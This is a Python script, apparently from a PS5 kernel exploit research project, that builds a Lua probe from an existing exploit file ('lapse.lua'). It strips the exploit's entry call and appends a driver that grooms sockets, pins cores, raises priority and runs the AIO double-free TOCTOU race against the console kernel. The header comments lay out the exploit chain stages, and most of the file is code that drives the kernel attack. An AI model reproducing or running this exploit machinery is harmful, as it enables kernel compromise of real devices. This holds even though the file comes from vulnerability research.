"""Generate N19: lapse race replica (verbatim machinery, bounded, traced).

Takes probes/phase24_jail_pfs/lapse.lua verbatim (minus the final
kexploit() entry call), appends an N19 driver that:
  - pools the same socket/addressing grooming and calls setup() verbatim
  - runs double_free_reqs2() verbatim with NUM_RACES=12 (was 100)
  - replaces the two unbounded wait_for() spins in race_one with a
    bounded variant so a dead worker thread cannot hang the probe
  - prints a verdict line BEFORE cleanup (cleanup is the lag/hang zone)

Output: probes/phase24_jail_pfs/n19_race_probe.lua
"""
import pathlib

SRC = pathlib.Path(r'E:\Proyectos\WIP\PS5-1410\PS5-14.10-Research\probes\phase24_jail_pfs\lapse.lua')
OUT = pathlib.Path(r'E:\Proyectos\WIP\PS5-1410\PS5-14.10-Research\probes\phase24_jail_pfs\n19_race_probe.lua')

lines = SRC.read_text(encoding='utf-8').splitlines()

# 1. drop the trailing entry call `kexploit()` (the last non-empty line)
while lines and lines[-1].strip() == '':
    lines.pop()
assert lines[-1].strip() == 'kexploit()', f'unexpected tail: {lines[-1]!r}'
lines.pop()

# 2. headers
HEADER = """\
-- CRASH_CLASS: MODERATE
-- PROBE N19: lapse double-free race replica, bounded + traced (14.23)
--
-- prior art:
--   probes/phase24_jail_pfs/lapse.lua  double_free_reqs2/race_one/
--     make_aliased_rthdrs (verbatim; n0llptr lapse, 14.10 shapes)
--   results/phase24_jail_pfs/n18_evf_mask_14_23_20261202.txt
--     (evf family alive, ENLARGE rv=0 -> the stage-2 gate is NOT evf)
--   results/phase24_jail_pfs/lapse_run_14_23_20261202.txt
--     (run 1 reached race attempt 1 suspend; run 2 died silent)
--   results/phase24_jail_pfs/kernel_1422_sysent_dump_20261202.txt
--     (sysent structure + AIO handlers resolved)
--   docs/AIO_DOUBLE_FREE_14_10.md (the 14.10 bug write-up)
--
-- Question: does the aio_multi_delete TOCTOU race still WIN on 14.23?
--   lapse stage-2 death locus on 14.23 was: after '[+] Double-free AIO'
--   print, before '[+] Leak kernel addresses'. Between those two prints
--   sit: race_one x NUM_RACES -> make_aliased_rthdrs -> leak_kernel_addrs.
--   The race machinery below is lapse verbatim; the changes are the
--   instrumented layer (NUM_RACES=12 bounded, bounded signal waits,
--   verdict line before any cleanup, per-phase prints). No evf phase,
--   no leak phase, no kernel-arw phase: pure race outcome.
-- Outcome mapping:
--   'won race at attempt N' + aliased sd_pair  -> race alive on 14.23;
--     lapse break is downstream (alias->evf) => next probe targets that.
--   'failed aio double free' after 12 attempts -> double-free race is
--     dead/different on 14.23 (N10/N11 id-pool restructure likely law).
--   attempt prints show poll/tcp-state per attempt for the ledger.
"""
BODY = '\n'.join(lines)

# 3. bounded waits: replace the two unbounded spins inside race_one
BODY = BODY.replace(
    '    wait_for(ready_signal, 1)',
    '    wait_for_bounded(ready_signal, 1, "ready")')
BODY = BODY.replace(
    '    wait_for(deletion_signal, 1)',
    '    wait_for_bounded(deletion_signal, 1, "deletion")')
assert 'wait_for_bounded(ready_signal' in BODY and 'wait_for_bounded(deletion_signal' in BODY

DRIVER = """


-- ============ N19 DRIVER (replaces kexploit entry) ============

-- bounded signal wait (2s-class spin; loader globals used by lapse only)
function wait_for_bounded(addr, threshold, tag)
    local spins = 0
    while memory.read_qword(addr):tonumber() ~= threshold do
        spins = spins + 1
        if spins >= 400000000 then
            error("wait_for_bounded timeout waiting on " .. tag)
        end
    end
end

print("[N19] driver start")
print("[N19] config: NUM_RACES bounded to 12; rest is lapse verbatim")

NUM_RACES = 12

local verdict = "PENDING"
local okbody, errbody = pcall(function()

    local prev_core = get_current_core()
    local prev_rtprio = get_rtprio()

    pin_to_core(MAIN_CORE)
    set_rtprio(MAIN_RTPRIO)
    printf("[N19] pinned core=%d prio=%d", get_current_core(), get_rtprio())

    local sockpair = memory.alloc(8)
    if syscall.socketpair(AF_UNIX, SOCK_STREAM, 0, sockpair):tonumber() == -1 then
        error("socketpair() error")
    end
    local block_fd = memory.read_dword(sockpair):tonumber()
    local unblock_fd = memory.read_dword(sockpair + 4):tonumber()
    printf("[N19] block_fd %d unblock_fd %d", block_fd, unblock_fd)

    local sds = {}
    local sds_alt = {}
    for i=1, NUM_SDS do sds[i] = new_socket() end
    for i=1, NUM_SDS_ALT do sds_alt[i] = new_socket() end
    printf("[N19] sockets ready: %d + %d", #sds, #sds_alt)

    print("[N19] setup() (block AIO submissions + 0x200 groom batches)")
    local block_id, groom_ids = setup(block_fd)
    printf("[N19] setup done: block_id=%s groom pool alive", hex(block_id[0]))

    local won_fail_note = nil
    local had_win = false
    local okrace, errrace = pcall(function()
        local res = double_free_reqs2(sds)
        if res ~= nil then
            had_win = true
            verdict = string.format("RACE WON + ALIASED sd_pair { %d, %d }", res[1], res[2])
        end
    end)
    if had_win == false and errrace ~= nil then
        won_fail_note = tostring(errrace)
    end

    if verdict == "PENDING" then
        verdict = "RACE NOT WON in 12 attempts (inner err: "
                  .. tostring(won_fail_note) .. ")"
    end

    print("[N19] race phase returned, pcall ok=" .. tostring(okrace))
    print("[N19 VERDICT] " .. verdict)

    print("[N19] cleanup begins (the increased-hang window: pool ops)")
    pcall(function()
        free_aios2(groom_ids, NUM_GROOMS)
        print("[N19] groom pool freed")
    end)
    pcall(function() aio_multi_wait(block_id, 1) end)
    pcall(function() aio_multi_delete(block_id, 1) end)
    print("[N19] block id reaped")
    for i=1,#sds do pcall(function() syscall.close(sds[i]) end) end
    print("[N19] sds closed")
    for i=1,#sds_alt do pcall(function() syscall.close(sds_alt[i]) end) end
    print("[N19] sds_alt closed")
    pcall(function() syscall.close(block_fd) end)
    pcall(function() syscall.close(unblock_fd) end)
    pcall(function() pin_to_core(prev_core) end)
    pcall(function() set_rtprio(prev_rtprio) end)
    print("[N19] cleanup done")
end)

if not okbody then
    print("[N19] body error: " .. tostring(errbody))
end
print("[N19 COMPLETE] " .. verdict)
"""

OUT.write_text(HEADER + '\n' + BODY + DRIVER, encoding='utf-8')
print(f'written {OUT} ({OUT.stat().st_size} bytes, {len(HEADER)+len(BODY)+len(DRIVER)} chars)')
